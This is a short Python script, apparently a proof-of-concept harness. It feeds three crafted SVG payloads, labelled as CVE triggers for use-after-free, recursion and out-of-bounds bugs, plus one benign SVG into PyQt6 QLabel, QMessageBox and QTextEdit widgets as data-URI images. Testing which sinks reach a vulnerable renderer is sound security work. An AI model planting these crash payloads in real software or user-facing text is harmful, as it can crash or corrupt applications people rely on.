import base64, os, sys
os.environ['QT_QPA_PLATFORM'] = 'offscreen'
from PyQt6.QtWidgets import QApplication, QLabel, QMessageBox, QTextEdit

BENIGN = b'<svg xmlns="http://www.w3.org/2000/svg" width="60" height="40"><rect width="60" height="40" fill="#3a7"/></svg>'
UAF_10729 = b'<svg>\n<text><pattern id="ptn" width="4" height="4"/></text>\n<g fill="url(#ptn) "/>\n</svg>'
REC_10728 = b'<svg stroke="url(#c)"><pattern height="2" width="4" id="c"/><path stroke="#F00" d="v2"/></svg>'
OOB_6210 = b'<svg><line x1="4" id="lledr" marker-end="url(#lledr)" stroke="#00f"/></svg>'

PAYLOADS = {'benign': BENIGN, 'cve10729': UAF_10729, 'cve10728': REC_10728, 'cve6210': OOB_6210}
sink, pname = sys.argv[1], sys.argv[2]
img = '<img src="data:image/svg+xml;base64,' + base64.b64encode(PAYLOADS[pname]).decode() + '">'

app = QApplication(sys.argv[:1])
if sink == 'qlabel':
    w = QLabel()
    w.setText('<b>Template name:</b> t<br><br>' + img)
    w.sizeHint()
    w.grab()
elif sink == 'qmessagebox':
    w = QMessageBox(QMessageBox.Icon.Warning, 'Error', 'ERROR: failed: ' + img)
    w.adjustSize()
    w.grab()
elif sink == 'qtextedit':
    w = QTextEdit()
    w.setHtml(img + "<br /><font color='red'>ERROR PERFORMING OPERATION</font>")
    w.resize(300, 200)
    w.grab()
print(f"DONE sink={sink} payload={pname}", flush=True)
